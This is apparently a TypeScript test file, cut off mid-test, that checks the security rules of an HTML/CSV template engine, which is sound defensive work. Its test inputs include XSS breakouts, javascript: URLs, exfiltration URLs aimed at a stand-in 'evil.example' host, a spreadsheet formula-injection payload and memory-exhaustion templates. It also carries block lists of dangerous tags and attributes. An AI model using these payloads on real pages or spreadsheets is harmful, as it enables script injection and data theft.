import { describe, expect, test } from "vite-plus/test";
import {
  DEFAULT_SECURITY,
  IR_VERSION,
  RenderLimitError,
  checkTemplate,
  compile,
  compileTemplate,
  completeTemplate,
  formatTemplate,
  parse,
  render,
  type CheckOptions,
  type JsonSchema,
} from "../src/index.ts";
import { parseConfig } from "../cli/config.ts";

const str: JsonSchema = { type: "string", description: "string" };
const schema: JsonSchema = {
  type: "object",
  description: "page",
  properties: {
    title: str,
    url: { type: "string", format: "uri", description: "url" },
    tags: { type: "array", description: "tags", maxItems: 3, items: str },
  },
  required: ["title", "url", "tags"],
};

const makeData = (overrides: Record<string, unknown> = {}) => ({
  title: "Page",
  url: "/a",
  tags: ["x", "y"],
  ...overrides,
});

const codesOf = (source: string, extra: Partial<CheckOptions> = {}) =>
  checkTemplate(source, { schema, ...extra }).diagnostics.map((d) => d.code);

const messageOf = (source: string, extra: Partial<CheckOptions> = {}) =>
  checkTemplate(source, { schema, ...extra }).diagnostics[0]?.message ?? "";

const renderOf = (source: string, extra: Partial<CheckOptions> = {}, data = makeData()) => {
  const result = compileTemplate(source, { schema, ...extra });
  if (!result.ok) throw new Error(result.diagnostics.map((d) => d.message).join("\n"));
  return render(result.program, data);
};

const without = (names: readonly string[], ...removed: string[]) =>
  names.filter((name) => !removed.includes(name));

describe("forbidden elements", () => {
  test("the default list forbids script, style, and form", () => {
    expect(codesOf('script(src="/a.js")')).toEqual(["security/forbidden-element"]);
    expect(codesOf('style { "p \\{ color: red }" }')).toEqual(["security/forbidden-element"]);
    expect(codesOf('form(action="/x") { }')).toEqual(["security/forbidden-element"]);
  });

  test("the message names the option that allows the element", () => {
    expect(messageOf('script(src="/a.js")')).toContain("the `security` option");
  });

  test("an empty list allows every element", () => {
    const security = { forbiddenElements: [] };
    expect(codesOf('form(action="/x") { input(name="q") }', { security })).toEqual([]);
    expect(codesOf('link(rel="stylesheet" href="/a.css")', { security })).toEqual([]);
    expect(codesOf('meta(charset="utf-8")', { security })).toEqual([]);
    expect(codesOf('iframe(src="/x")', { security })).toEqual([]);
  });

  test("a platform removes one element from the default list", () => {
    const security = { forbiddenElements: without(DEFAULT_SECURITY.forbiddenElements, "form") };
    expect(codesOf('form(action="/x") { }', { security })).toEqual([]);
    expect(codesOf('script(src="/a.js")', { security })).toEqual(["security/forbidden-element"]);
  });

  test("a platform forbids an element of its own", () => {
    const security = { forbiddenElements: ["marquee", "DIALOG"] };
    expect(codesOf('marquee { "x" }', { security })).toEqual(["security/forbidden-element"]);
    expect(messageOf('marquee { "x" }', { security })).toContain("security.forbiddenElements");
    expect(codesOf("dialog { }", { security })).toEqual(["security/forbidden-element"]);
    expect(codesOf('script(src="/a.js")', { security })).toEqual([]);
  });

  test("completion offers the elements the rules allow", () => {
    const labels = (extra: Partial<CheckOptions>) =>
      completeTemplate("", 0, { schema, ...extra }).map((item) => item.label);
    expect(labels({})).not.toContain("script");
    expect(labels({ security: false })).toContain("script");
    expect(labels({ security: { forbiddenElements: ["table"] } })).not.toContain("table");
  });

  test("a custom element is accepted under every rule", () => {
    expect(codesOf('my-card(name="x") { "hi" }')).toEqual([]);
    expect(renderOf('my-card(name="x") { "hi" }')).toBe('<my-card name="x">hi</my-card>');
  });
});

describe("forbidden attributes", () => {
  test("the default list forbids style, event handlers, and srcdoc", () => {
    expect(codesOf('p(style="color: red") { }')).toEqual(["security/forbidden-attribute"]);
    expect(codesOf('button(onclick="go()") { }')).toEqual(["security/forbidden-attribute"]);
    expect(messageOf('p(style="color: red") { }')).toContain("the `security` option");
  });

  test("an empty list allows every attribute", () => {
    const security = { forbiddenAttributes: [] };
    expect(renderOf('p(style="color: red" onclick="go()") { }', { security })).toBe(
      '<p style="color: red" onclick="go()"></p>',
    );
  });

  test("a value in an allowed attribute is escaped as an attribute", () => {
    const security = { forbiddenAttributes: [] };
    const html = renderOf('p(style="color: {title}") { }', { security }, makeData({ title: '"x' }));
    expect(html).toBe('<p style="color: &quot;x"></p>');
  });

  test("a name that ends in * forbids every attribute with that start", () => {
    const security = { forbiddenAttributes: ["data-track-*", "id"] };
    expect(codesOf('p(data-track-click="1") { }', { security })).toEqual([
      "security/forbidden-attribute",
    ]);
    expect(codesOf('p(id="x") { }', { security })).toEqual(["security/forbidden-attribute"]);
    expect(codesOf('p(data-id="x" style="color: red") { }', { security })).toEqual([]);
  });

  test("an SVG animation cannot set a forbidden attribute or a URL attribute", () => {
    const source = (target: string) => `svg { a { set(attributeName="${target}" to="x") } }`;
    expect(codesOf(source("href"))).toEqual(["security/forbidden-attribute"]);
    expect(codesOf(source("onclick"))).toEqual(["security/forbidden-attribute"]);
    expect(codesOf(source("href"), { security: false })).toEqual([]);
  });
});

describe("URL schemes", () => {
  test("the default schemes are http, https, and mailto", () => {
    expect(codesOf('a(href="tel:0312345678") { "call" }')).toEqual(["security/unsafe-url"]);
    expect(messageOf('a(href="tel:0312345678") { "call" }')).toContain(
      "only allows http:, https:, mailto:, or relative URLs",
    );
    expect(codesOf('a(href="mailto:a@example.com") { "mail" }')).toEqual([]);
  });

  test("a platform adds a scheme", () => {
    const security = { urlSchemes: [...DEFAULT_SECURITY.urlSchemes, "tel:"] };
    expect(codesOf('a(href="TEL:0312345678") { "call" }', { security })).toEqual([]);
    expect(codesOf('a(href="sms:1") { "x" }', { security })).toEqual(["security/unsafe-url"]);
    expect(messageOf('a(href="sms:1") { "x" }', { security })).toContain(
      "only allows http:, https:, mailto:, tel:, or relative URLs",
    );
  });

  test("the schemes apply to the value of a field when the page is rendered", () => {
    const security = { urlSchemes: ["https", "tel"] };
    const html = (url: string) => renderOf('a(href=url) { "x" }', { security }, makeData({ url }));
    expect(html("tel:1")).toBe('<a href="tel:1">x</a>');
    expect(html("/a?b#c")).toBe('<a href="/a?b#c">x</a>');
    expect(html("mailto:a@example.com")).toBe('<a href="about:invalid#loominate">x</a>');
    expect(html("java\tscript:alert(1)")).toBe('<a href="about:invalid#loominate">x</a>');
  });

  test("a program carries the schemes only when they are not the default ones", () => {
    const programOf = (extra: Partial<CheckOptions>) => {
      const result = compileTemplate('a(href=url) { "x" }', { schema, ...extra });
      if (!result.ok) throw new Error("not compiled");
      return result.program;
    };
    expect(programOf({}).schemes).toBeUndefined();
    expect(programOf({ security: { urlSchemes: ["mailto", "HTTPS", "http"] } }).schemes).toBe(
      undefined,
    );
    expect(programOf({ security: { urlSchemes: ["tel", "https"] } }).schemes).toEqual([
      "https",
      "tel",
    ]);
    expect(programOf({ security: false }).schemes).toBeUndefined();
    expect(programOf({}).version).toBe(IR_VERSION);
  });

  test("an empty list accepts only URLs without a scheme", () => {
    const security = { urlSchemes: [] };
    expect(messageOf('a(href="https://example.com/") { "x" }', { security })).toContain(
      "href attribute only allows relative URLs",
    );
    expect(codesOf('a(href="/a") { "x" }', { security })).toEqual([]);
  });

  test("javascript: is reported by its own code unless the platform lists it", () => {
    const source = 'a(href="javascript:go()") { "x" }';
    expect(codesOf(source)).toEqual(["security/javascript-url"]);
    expect(codesOf(source, { security: { urlSchemes: ["javascript"] } })).toEqual([]);
  });

  test("false accepts every URL and any string as a URL", () => {
    const security = { urlSchemes: false } as const;
    expect(codesOf('a(href="javascript:go()") { "x" }', { security })).toEqual([]);
    expect(codesOf('a(href=title) { "x" }')).toEqual(["type/url-required"]);
    const html = renderOf('a(href=title) { "x" }', { security }, makeData({ title: 'data:x,"' }));
    expect(html).toBe('<a href="data:x,&quot;">x</a>');
  });
});

describe("external resources", () => {
  test("the default refuses a resource of another server", () => {
    const source = 'img(src="https://cdn.example.com/a.png" alt="")';
    expect(codesOf(source)).toEqual(["security/external-resource"]);
    expect(codesOf('img(src="data:image/png;base64,AA" alt="")')).toEqual(["security/unsafe-url"]);
  });

  test("a platform allows them", () => {
    const security = { externalResources: true };
    expect(renderOf('img(src="https://cdn.example.com/a.png" alt="")', { security })).toBe(
      '<img src="https://cdn.example.com/a.png" alt="">',
    );
    expect(codesOf('img(src="data:image/png;base64,AA" alt="")', { security })).toEqual([
      "security/unsafe-url",
    ]);
    expect(codesOf('img(src="javascript:go()" alt="")', { security })).toEqual([
      "security/javascript-url",
    ]);
  });

  test("a CSS url() refers outside the document only when they are allowed", () => {
    const source = 'svg { rect(fill="url(https://example.com/a.svg#p)") }';
    expect(codesOf(source)).toEqual(["security/external-resource"]);
    expect(codesOf(source, { security: { externalResources: true } })).toEqual([]);
  });

  test("a CSS value of a field is output as written when they are allowed", () => {
    const source = "svg { rect(fill=title) }";
    const data = makeData({ title: "url(https://example.com/a.svg#p)" });
    expect(renderOf(source, {}, data)).toBe('<svg><rect fill=""></rect></svg>');
    expect(renderOf(source, { security: { externalResources: true } }, data)).toBe(
      '<svg><rect fill="url(https://example.com/a.svg#p)"></rect></svg>',
    );
  });
});

describe("security: false", () => {
  const off = { security: false } as const;

  test("a template writes a whole page", () => {
    const source = `html(lang="en") {
  head {
    meta(charset="utf-8")
    title { =title }
    link(rel="stylesheet" href="https://cdn.example.com/a.css")
    style { "body \\{ margin: 0 } a > b \\{ color: red }" }
  }
  body(onload="start()") {
    h1(style="color: red") { =title }
    a(href="tel:0312345678") { "Call" }
    script(src="/app.js")
    script { "if (a < b && c) \\{ go('x') }" }
  }
}`;
    expect(renderOf(source, off, makeData({ title: "A & B" }))).toBe(
      '<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><title>A &amp; B</title>' +
        '<link rel="stylesheet" href="https://cdn.example.com/a.css">' +
        "<style>body { margin: 0 } a > b { color: red }</style></head>" +
        '<body onload="start()"><h1 style="color: red">A &amp; B</h1>' +
        '<a href="tel:0312345678">Call</a><script src="/app.js"></script>' +
        "<script>if (a < b && c) { go('x') }</script></body></html>",
    );
  });

  test("values are still escaped", () => {
    const html = renderOf("p(title=title) { =title }", off, makeData({ title: '<b>"' }));
    expect(html).toBe('<p title="&lt;b&gt;&quot;">&lt;b&gt;"</p>');
  });

  test("the rules of the language still apply", () => {
    expect(codesOf("p { =missing }", off)).toEqual(["type/unknown-field"]);
    expect(codesOf('img(src="/a.png")', off)).toEqual(["a11y/img-alt"]);
  });
});

describe("the text of script and style", () => {
  const off = { security: false } as const;

  test("a value cannot be put in the text", () => {
    expect(codesOf("script { =title }", off)).toEqual(["structure/raw-text"]);
    expect(codesOf('style { "a \\{ color: {title} }" }', off)).toEqual(["structure/raw-text"]);
    expect(codesOf('script { b { "x" } }', off)).toEqual(["structure/raw-text"]);
    expect(messageOf("script { =title }", off)).toContain("`data-id=id`");
  });

  test("the text cannot end the element", () => {
    expect(codesOf("script { \"a = '</SCRIPT>'\" }", off)).toEqual(["structure/raw-text"]);
    expect(codesOf("script { \"a = '<!-- x'\" }", off)).toEqual(["structure/raw-text"]);
    expect(codesOf("style { \"a::after \\{ content: '</style>' }\" }", off)).toEqual([
      "structure/raw-text",
    ]);
    expect(codesOf('style { "/* <!-- */" }', off)).toEqual([]);
  });

  test("a condition and a list choose the text", () => {
    const source = 'style { if title { ".a \\{ }" } each tag in tags { ".t \\{ }" } }';
    expect(renderOf(source, off)).toBe("<style>.a { }.t { }.t { }</style>");
  });

  test("text outside script and style is escaped as before", () => {
    expect(renderOf('p { "a < b" } script { "a < b" } p { "c > d" }', off)).toBe(
      "<p>a &lt; b</p><script>a < b</script><p>c &gt; d</p>",
    );
  });

  test("a script of another server follows the rule of external resources", () => {
    const security = { forbiddenElements: [] };
    expect(codesOf('script(src="https://cdn.example.com/a.js")', { security })).toEqual([
      "security/external-resource",
    ]);
  });
});

describe("the doctype", () => {
  test("an html element starts with the doctype", () => {
    expect(renderOf('html { body { "x" } }')).toBe("<!DOCTYPE html><html><body>x</body></html>");
  });

  test("a fragment has no doctype", () => {
    expect(renderOf('main { "x" }')).toBe("<main>x</main>");
  });
});

describe("rules a platform turns off", () => {
  test("a11y/img-alt", () => {
    expect(codesOf('img(src="/a.png")')).toEqual(["a11y/img-alt"]);
    expect(codesOf('img(src="/a.png")', { disable: ["a11y/img-alt"] })).toEqual([]);
  });

  test("structure/unknown-element", () => {
    expect(codesOf('foo { "x" }')).toEqual(["structure/unknown-element"]);
    expect(renderOf('foo { "x" }', { disable: ["structure/unknown-element"] })).toBe(
      "<foo>x</foo>",
    );
  });

  test("schema/description", () => {
    const bare: JsonSchema = {
      type: "object",
      properties: { title: { type: "string" }, tags: { type: "array", items: { type: "string" } } },
      required: ["title", "tags"],
    };
    const codes = (extra: Partial<CheckOptions>) =>
      checkTemplate("p { =title }", { schema: bare, ...extra }).diagnostics.map((d) => d.code);
    expect(codes({})).toContain("schema/description");
    expect(codes({ disable: ["schema/description"] })).toEqual(["schema/max-items"]);
  });
});

describe("lists without maxItems", () => {
  const open: JsonSchema = {
    type: "object",
    description: "page",
    properties: {
      title: str,
      rows: { type: "array", description: "rows", items: str },
      few: { type: "array", description: "few", maxItems: 2, items: str },
    },
    required: ["title", "rows", "few"],
  };
  const disable = ["schema/max-items"] as const;
  const programOf = (source: string, limits?: CheckOptions["limits"]) => {
    const result = compileTemplate(source, { schema: open, disable, limits });
    if (!result.ok) throw new Error(result.diagnostics.map((d) => d.code).join(","));
    return result.program;
  };
  const rows = (count: number) => ({
    title: "T",
    rows: Array.from({ length: count }, (_, i) => `r${i}`),
    few: ["a"],
  });

  test("are refused by default and accepted when the rule is off", () => {
    const codes = (extra: Partial<CheckOptions>) =>
      checkTemplate("p { =title }", { schema: open, ...extra }).diagnostics.map((d) => d.code);
    expect(codes({})).toEqual(["schema/max-items"]);
    expect(codes({ disable })).toEqual([]);
  });

  test("a maxItems that is not a whole number is still refused", () => {
    const bad: JsonSchema = {
      type: "array",
      description: "bad",
      maxItems: 1.5,
      items: str,
    };
    const result = checkTemplate("p { }", {
      schema: { ...open, properties: { ...open.properties, bad } },
      disable,
    });
    expect(result.diagnostics.map((d) => d.code)).toEqual(["schema/max-items"]);
  });

  test("a template that goes through such a list has no bound and is accepted", () => {
    const program = programOf("ul { each row in rows { li { =row } } }");
    expect(program.maxOps).toBe(Number.POSITIVE_INFINITY);
    expect(render(program, rows(3))).toBe("<ul><li>r0</li><li>r1</li><li>r2</li></ul>");
  });

  test("the engine still stops its rendering at the operation limit", () => {
    const program = programOf("ul { each row in rows { li { =row } } }");
    expect(() => render(program, rows(100_000))).toThrow(RenderLimitError);
    expect(() => render(program, rows(50), { limit: 100 })).toThrow(RenderLimitError);
  });

  test("a template that does not use the list keeps its bound", () => {
    expect(programOf("p { =title } each f in few { b { =f } }").maxOps).toBeLessThan(20);
  });

  test("take gives the list a bound again", () => {
    const program = programOf("each row in rows | take(3) { li { =row } }");
    expect(Number.isFinite(program.maxOps)).toBe(true);
    expect(render(program, rows(10))).toBe("<li>r0</li><li>r1</li><li>r2</li>");
  });

  test("a template with a bound over the limit is still refused", () => {
    const source = "each a in few { each b in few { each c in few { i { =c } } } }";
    const result = checkTemplate(source, { schema: open, disable, limits: { ops: 10 } });
    expect(result.diagnostics.map((d) => d.code)).toEqual(["limit/ops"]);
  });

  test("a list built with let from such a list has no bound either", () => {
    const source = `let names = array { each row in rows { =row } }
ul { each name in names { li { =name } } }
p { =names | size } p { =rows | json }`;
    const program = programOf(source);
    expect(program.maxOps).toBe(Number.POSITIVE_INFINITY);
    expect(render(program, rows(2))).toBe(
      '<ul><li>r0</li><li>r1</li></ul><p>2</p><p>["r0","r1"]</p>',
    );
  });

  test("a program written as JSON renders the same", () => {
    const program = programOf("ul { each row in rows { li { =row } } }");
    const stored: unknown = JSON.parse(JSON.stringify(program));
    expect(render(stored as typeof program, rows(2))).toBe("<ul><li>r0</li><li>r1</li></ul>");
  });
});

describe("the rules in a configuration file", () => {
  const views = [{ files: [], schema: "s.json" }];

  test("security is false or an object of rules", () => {
    expect(parseConfig({ views, security: false }).security).toBe(false);
    expect(
      parseConfig({
        views,
        security: { forbiddenElements: ["script"], urlSchemes: false, externalResources: true },
      }).security,
    ).toEqual({ forbiddenElements: ["script"], urlSchemes: false, externalResources: true });
    expect(parseConfig({ views }).security).toBeUndefined();
  });

  test("a rule of the wrong shape is refused", () => {
    expect(() => parseConfig({ views, security: true })).toThrow("security must be false or");
    expect(() => parseConfig({ views, security: { forbiddenElements: "script" } })).toThrow(
      "security.forbiddenElements must be an array of strings",
    );
    expect(() => parseConfig({ views, security: { urlSchemes: "tel" } })).toThrow(
      "security.urlSchemes must be an array of strings",
    );
    expect(() => parseConfig({ views, security: { externalResources: 1 } })).toThrow(
      "security.externalResources must be true or false",
    );
    expect(() => parseConfig({ views, security: { formulas: "no" } })).toThrow(
      "security.formulas must be true or false",
    );
    expect(parseConfig({ views, security: { formulas: true } }).security).toEqual({
      formulas: true,
    });
  });

  test("disable lists rules by their code", () => {
    expect(parseConfig({ views, disable: ["a11y/img-alt"] }).disable).toEqual(["a11y/img-alt"]);
    expect(() => parseConfig({ views, disable: ["type/nullable"] })).toThrow(
      "disable contains an unsupported rule; allowed: a11y/img-alt, structure/unknown-element, schema/description, schema/max-items",
    );
  });
});

describe("formulas in a table", () => {
  const table: JsonSchema = {
    type: "object",
    description: "sheet",
    properties: {
      name: str,
      amount: { type: "number", description: "amount" },
    },
    required: ["name", "amount"],
  };
  const csvOf = (source: string, data: unknown, security?: CheckOptions["security"]): string => {
    const result = compileTemplate(source, { schema: table, format: "csv", security });
    if (!result.ok) throw new Error(JSON.stringify(result.diagnostics));
    return render(result.program, data);
  };
  const source = "row { =name =amount }";

  test("a text that would start a formula is written after a quote mark", () => {
    for (const start of ["=", "+", "-", "@", "\t", "\r", "\n", "＝", "＋", "－", "＠"]) {
      const name = `${start}SUM(A1:A9)`;
      expect(csvOf(source, { name, amount: 1 })).toBe(`"'${name}","1"\r\n`);
    }
  });

  test("other text and numbers are written as they are", () => {
    expect(csvOf(source, { name: "a=b", amount: -5 })).toBe('"a=b","-5"\r\n');
    expect(csvOf(source, { name: "", amount: 0 })).toBe('"","0"\r\n');
    expect(csvOf(source, { name: "-", amount: 0 })).toBe('"-","0"\r\n');
    expect(csvOf(source, { name: "=", amount: 0 })).toBe('"=","0"\r\n');
  });

  test("a cell the template writes itself follows the same rule", () => {
    expect(csvOf('row { "=1+1" "{amount}" }', { name: "n", amount: -5 })).toBe(`"'=1+1","'-5"\r\n`);
  });

  test("a quote in the text is still doubled", () => {
    expect(csvOf(source, { name: '=1+2";=1+2', amount: 1 })).toBe(`"'=1+2"";=1+2","1"\r\n`);
  });

  test("a platform that trusts its data writes every cell as it is", () => {
    const data = { name: "=SUM(A1:A9)", amount: 1 };
    expect(csvOf(source, data, { formulas: true })).toBe('"=SUM(A1:A9)","1"\r\n');
    expect(csvOf(source, data, false)).toBe('"=SUM(A1:A9)","1"\r\n');
    expect(csvOf(source, data, { formulas: false })).toBe(`"'=SUM(A1:A9)","1"\r\n`);
  });

  test("leading spaces or vertical whitespace before formula triggers are prefixed", () => {
    for (const name of [" =1+1", "  +cmd|' /C calc'!A0", "\v=1+1", "\f-1+1", " @SUM(A1)"]) {
      expect(csvOf(source, { name, amount: 1 })).toBe(`"'${name}","1"\r\n`);
    }
  });

  test("the rule does not change the other formats", () => {
    const html = compileTemplate("p { =name }", { schema: table });
    if (!html.ok) throw new Error(JSON.stringify(html.diagnostics));
    expect(render(html.program, { name: "=1+1", amount: 1 })).toBe("<p>=1+1</p>");
    expect(html.program.formulas).toBeUndefined();
  });
});

describe("hardening and regression coverage", () => {
  const richSchema: JsonSchema = {
    type: "object",
    description: "page",
    properties: {
      title: str,
      body: { type: "string", contentMediaType: "text/html", description: "sanitized HTML" },
      url: { type: "string", format: "uri", description: "url" },
      ok: { type: "boolean", description: "flag" },
      tags: { type: "array", maxItems: 5, items: str, description: "tags" },
    },
    required: ["title", "body", "url", "ok", "tags"],
  };

  test("blocks split raw-text breakouts across adjacent strings, if branches, and each loops", () => {
    const styleOnly = {
      forbiddenElements: DEFAULT_SECURITY.forbiddenElements.filter((el) => el !== "style"),
    };
    const scriptOnly = {
      forbiddenElements: DEFAULT_SECURITY.forbiddenElements.filter((el) => el !== "script"),
    };
    expect(
      codesOf('style { "</sty" "le><script>alert(1)</script>" }', {
        schema: richSchema,
        security: styleOnly,
      }),
    ).toEqual(["structure/raw-text"]);
    expect(
      codesOf('style { each i in 1..2 { "le></sty" } }', {
        schema: richSchema,
        security: styleOnly,
      }),
    ).toEqual(["structure/raw-text"]);
    expect(
      codesOf('script { "<!" "-- <script>" }', { schema: richSchema, security: scriptOnly }),
    ).toEqual(["structure/raw-text"]);
    expect(
      codesOf('script { "<" if ok { "/script>" } }', { schema: richSchema, security: scriptOnly }),
    ).toEqual(["structure/raw-text"]);
    expect(
      codesOf('script { if ok { "</" } if ok { "script>" } }', {
        schema: richSchema,
        security: scriptOnly,
      }),
    ).toEqual(["structure/raw-text"]);
    // Escaped JSON output separates raw text and does not trigger false positives.
    expect(
      codesOf('script { "</scr" =title | json "ipt>" }', {
        schema: richSchema,
        security: scriptOnly,
      }),
    ).toEqual([]);
  });

  test("blocks raw HTML and platform components inside RCDATA and foreign content", () => {
    const opts: CheckOptions = {
      schema: richSchema,
      platformComponents: { Widget: { props: ["id"] } },
    };
    expect(codesOf("title { =body }", opts)).toEqual(["type/html-context"]);
    expect(codesOf("textarea { =body }", opts)).toEqual(["type/html-context"]);
    expect(codesOf("svg { desc { =body } }", opts)).toEqual(["type/html-context"]);
    expect(codesOf("math { mtext { =body } }", opts)).toEqual(["type/html-context"]);
    expect(codesOf("textarea { Widget(id=title) }", opts)).toEqual(["component/html-context"]);
    expect(codesOf("svg { Widget(id=title) }", opts)).toEqual(["component/html-context"]);
    expect(codesOf('textarea { p { "x" } }', opts)).toEqual(["structure/rcdata-element"]);
    // Propagates into component slots placed inside RCDATA or foreign content.
    expect(codesOf("component Wrap() { textarea { =slot } }\nWrap { =body }", opts)).toEqual([
      "type/html-context",
    ]);
    // Plain text in textarea/title is allowed and HTML-escaped.
    const plain = compileTemplate("textarea { =title }", { schema: richSchema });
    expect(plain.ok).toBe(true);
    if (plain.ok) {
      expect(
        render(plain.program, {
          title: "</textarea><script>alert(1)</script>",
          body: "",
          url: "/",
          ok: true,
          tags: [],
        }),
      ).toBe("<textarea>&lt;/textarea&gt;&lt;script&gt;alert(1)&lt;/script&gt;</textarea>");
    }
  });

  test("blocks multi-URL external resource exfiltration and schemaless literal URL bypasses", () => {
    expect(
      codesOf('img(srcset="#a, https://evil.example/exfil?d={title}" alt="")', {
        schema: richSchema,
      }),
    ).toEqual(["type/url-required"]);
    expect(
      codesOf('a(href="/" ping="#a https://evil.example/exfil?d={title}") { "go" }', {
        schema: richSchema,
      }),
    ).toEqual(["type/url-required"]);
    expect(
      codesOf('let u = "/local.png 1x, https://evil.example/t.png 2x"\nimg(srcset=u alt="")', {
        schema: richSchema,
      }),
    ).toEqual(["type/url-required"]);
    // Schemaless ?? and inline if still validate non-unknown literal branches.
    expect(
      checkTemplate('img(src=(missing ?? "https://evil.example/a.png") alt="")').diagnostics.map(
        (d) => d.code,
      ),
    ).toEqual(["type/url-required"]);
    expect(
      checkTemplate(
        'img(src=(if missing then "/a.png" else "https://evil.example/a.png") alt="")',
      ).diagnostics.map((d) => d.code),
    ).toEqual(["type/url-required"]);
  });

  test("enforces imagesrcset, SVG attributeName with externalResources: false, and protocol-relative URLs", () => {
    const allowLink = {
      forbiddenElements: DEFAULT_SECURITY.forbiddenElements.filter((el) => el !== "link"),
    };
    expect(
      codesOf('link(rel="preload" as="image" imagesrcset="https://evil.example/a.png 1x")', {
        security: allowLink,
      }),
    ).toEqual(["security/external-resource"]);
    expect(
      codesOf('link(rel="preload" as="image" imagesrcset="javascript:alert(1) 1x")', {
        security: allowLink,
      }),
    ).toEqual(["security/javascript-url"]);
    // SVG attributeName cannot target href even when urlSchemes is false if externalResources is false.
    expect(
      codesOf('svg { image { set(attributeName="href" to="https://evil.example/x.png") } }', {
        security: { forbiddenAttributes: [], urlSchemes: false, externalResources: false },
      }),
    ).toEqual(["security/forbidden-attribute"]);
    // Protocol-relative URLs are rejected when urlSchemes excludes http/https.
    expect(
      codesOf('a(href="//evil.example/phish") { "go" }', { security: { urlSchemes: [] } }),
    ).toEqual(["security/unsafe-url"]);
    // Single-scheme diagnostic has no stray comma.
    expect(
      messageOf('a(href="ftp://example.com") { "go" }', { security: { urlSchemes: ["https"] } }),
    ).toBe("href attribute only allows https: or relative URLs");
  });

  test("rejects all default forbidden elements and srcdoc attribute", () => {
    for (const el of [
      "iframe",
      "frame",
      "object",
      "embed",
      "base",
      "link",
      "meta",
      "fencedframe",
      "plaintext",
      "xmp",
      "noembed",
      "noframes",
      "sCrIpT",
    ]) {
      expect(codesOf(`${el} { }`)).toContain("security/forbidden-element");
    }
    expect(codesOf("ScRiPt { }")).toEqual(["component/unknown"]);
    expect(codesOf('div(srcdoc="<script>1</script>") { }')).toEqual([
      "security/forbidden-attribute",
    ]);
  });

  test("aborts string-doubling memory spikes and repeated large-string filter DoS", () => {
    const doubling = [
      `let s0 = "${"a".repeat(64)}"`,
      'let s1 = "{s0}{s0}{s0}{s0}{s0}{s0}{s0}{s0}"',
      'let s2 = "{s1}{s1}{s1}{s1}{s1}{s1}{s1}{s1}"',
      'let s3 = "{s2}{s2}{s2}{s2}{s2}{s2}{s2}{s2}"',
      'let s4 = "{s3}{s3}{s3}{s3}{s3}{s3}{s3}{s3}"',
      'let s5 = "{s4}{s4}{s4}{s4}{s4}{s4}{s4}{s4}"',
    ].join("\n");
    const loopFilter = compileTemplate(`${doubling}\neach i in 1..10000 { let x = s5 | upcase }`, {
      schema: richSchema,
    });
    expect(loopFilter.ok).toBe(true);
    if (loopFilter.ok) {
      expect(() =>
        render(loopFilter.program, { title: "", body: "", url: "/", ok: true, tags: [] }),
      ).toThrow(RenderLimitError);
    }
    const loopJson = compileTemplate(`${doubling}\neach i in 1..10000 { let x = s5 | json }`, {
      schema: richSchema,
    });
    expect(loopJson.ok).toBe(true);
    if (loopJson.ok) {
      expect(() =>
        render(loopJson.program, { title: "", body: "", url: "/", ok: true, tags: [] }),
      ).toThrow(RenderLimitError);
    }
    const bigClasses = compileTemplate(`${doubling}\ndiv(${"class=s5 ".repeat(20)}) { }`, {
      schema: richSchema,
    });
    expect(bigClasses.ok).toBe(true);
    if (bigClasses.ok) {
      expect(() =>
        render(bigClasses.program, { title: "", body: "", url: "/", ok: true, tags: [] }),
      ).toThrow(RenderLimitError);
    }
  });

  test("DEFAULT_SECURITY is frozen and cannot be mutated", () => {
    expect(Object.isFrozen(DEFAULT_SECURITY)).toBe(true);
    expect(Object.isFrozen(DEFAULT_SECURITY.forbiddenElements)).toBe(true);
    expect(Object.isFrozen(DEFAULT_SECURITY.forbiddenAttributes)).toBe(true);
    expect(Object.isFrozen(DEFAULT_SECURITY.urlSchemes)).toBe(true);
  });

  test("nullable filters and inline if omit null attributes instead of rendering empty strings", () => {
    const compiled = compileTemplate(
      'let a = tags | first\nlet b = if ok then "yes"\ndiv(title=a data-b=b) { }',
      { schema: richSchema },
    );
    expect(compiled.ok).toBe(true);
    if (compiled.ok) {
      expect(render(compiled.program, { title: "", body: "", url: "/", ok: false, tags: [] })).toBe(
        "<div></div>",
      );
    }
  });

  test("strips internal binding suffixes from diagnostics and handles empty filter keys", () => {
    const d1 = checkTemplate("let note = tags | first\np { =note }", {
      schema: richSchema,
    }).diagnostics;
    expect(d1[0]?.message).not.toContain("#");
    expect(d1[0]?.message).toContain("`note`");
    const d2 = checkTemplate("p { =(if ok then title) | upcase }", {
      schema: richSchema,
    }).diagnostics;
    expect(d2[0]?.message).toContain("this expression may be null");
  });

  test("handles null-defaulted props with != null, concat, comparisons, multiline attr filters, and nested duplicate keys", () => {
    expect(
      codesOf(
        'component C(items = null, count = null) {\n  if items != null { each x in items { =x } }\n  if count { "n={count}" if count > 0 { "pos" } }\n}\nC()',
        { schema: richSchema },
      ),
    ).toEqual([]);
    const multi = compileTemplate('div(title="line1\nline2" | upcase) { }', {
      schema: richSchema,
    });
    expect(multi.ok).toBe(true);
    if (multi.ok) {
      expect(render(multi.program, { title: "", body: "", url: "/", ok: true, tags: [] })).toBe(
        '<div title="LINE1\nLINE2"></div>',
      );
    }
    const dupKeys = checkTemplate('object { "a": "1" if ok { if ok { "a": "2" } } }', {
      schema: richSchema,
      format: "json",
    }).diagnostics.filter((d) => d.code === "structure/duplicate-key");
    expect(dupKeys).toHaveLength(1);
  });

  test("handles distinct recursive $defs merging, comment edge cases, and prop comments without crashing", () => {
    const recSchema: JsonSchema = {
      type: "object",
      description: "root",
      properties: {
        a: { $ref: "#/$defs/nodeA" },
        b: { $ref: "#/$defs/nodeB" },
      },
      $defs: {
        nodeA: {
          type: "object",
          description: "A",
          properties: {
            name: str,
            children: {
              type: "array",
              maxItems: 2,
              description: "c",
              items: { $ref: "#/$defs/nodeA" },
            },
          },
          required: ["name", "children"],
        },
        nodeB: {
          type: "object",
          description: "B",
          properties: {
            name: str,
            children: {
              type: "array",
              maxItems: 3,
              description: "c",
              items: { $ref: "#/$defs/nodeB" },
            },
          },
          required: ["name", "children"],
        },
      },
    };
    expect(codesOf("let xs = array { =a =b }\np { }", { schema: recSchema })).toEqual([]);
    expect(codesOf("/*/\np { }", { schema: richSchema })).toContain("syntax/foreign");
    expect(codesOf("<!-->\np { }", { schema: richSchema })).toContain("syntax/foreign");
    expect(
      codesOf("component C(\n  a, // first prop\n  b = 1,\n) { =a }\nC(a=title)", {
        schema: richSchema,
      }),
    ).toEqual([]);
  });

  test("rejects interpolated fragment URLs in multi-URL attributes even via let, ??, if, or props", () => {
    expect(codesOf('let u = "#a{title}"\nimg(srcset=u alt="")')).toContain("type/url-required");
    expect(codesOf('let u = url ?? "#a{title}"\nimg(srcset=u alt="")')).toContain(
      "type/url-required",
    );
    expect(
